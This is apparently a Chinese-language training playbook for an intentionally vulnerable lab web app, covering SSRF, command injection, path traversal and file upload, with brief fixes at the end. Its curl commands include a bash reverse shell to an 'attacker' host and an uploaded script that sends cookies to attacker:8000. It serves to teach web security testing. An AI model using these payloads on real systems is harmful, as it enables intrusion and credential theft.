# Playbook 02：SSRF、命令注入、路徑穿越、檔案上傳

目標：vuln-web。授權範圍：本 lab。

## 1. SSRF

`/fetch?url=` 會幫你請求任意 URL。

```bash
# 打內網服務
curl -s 'http://127.0.0.1:8080/fetch?url=http://internal-app:9000/debug'
# 打雲端 metadata（在雲端網路內才有；lab 用 localstack 模擬）
curl -s 'http://127.0.0.1:8080/fetch?url=http://localstack:4566/_localstack/health'
# 打本機管理介面
curl -s 'http://127.0.0.1:8080/fetch?url=http://127.0.0.1:5000/admin'
```

用 labkit：

```bash
labkit ssrf http://127.0.0.1:8080/fetch url http://internal-app:9000/debug
```

## 2. OS command injection

`/ping?host=` 用 `sh -c`。

```bash
curl -s 'http://127.0.0.1:8080/ping?host=127.0.0.1;id'
curl -s 'http://127.0.0.1:8080/ping?host=127.0.0.1;cat%20/flag/admin.txt'
# 反彈 shell 到 attacker
curl -s 'http://127.0.0.1:8080/ping?host=127.0.0.1;bash%20-i%20>%26%20/dev/tcp/attacker/4444%200>%261'
```

（attacker 端先 `nc -lvnp 4444`）

## 3. 路徑穿越

```bash
curl -s 'http://127.0.0.1:8080/file?name=../../etc/passwd'
curl -s 'http://127.0.0.1:8080/file?name=../../flag/admin.txt'
```

## 4. 無限制檔案上傳 → 儲存型 XSS / RCE

```bash
cat > /tmp/x.html <<'EOF'
<script>fetch('http://attacker:8000/'+document.cookie)</script>
EOF
curl -s -F 'file=@/tmp/x.html' http://127.0.0.1:8080/upload
# 之後開 http://127.0.0.1:8080/uploads/x.html
```

## 修補

- SSRF：scheme 白名單、解析後檢查每個 IP 是否私有段、禁止 redirect 到私有段。
- 命令注入：不用 shell，`Command::new("ping").arg("-c").arg("1").arg(host)` + 驗證 host。
- 路徑穿越：`canonicalize()` 後確認仍在 base 目錄內。
- 上傳：白名單副檔名、重新命名、存在非 web root、`Content-Disposition: attachment`。
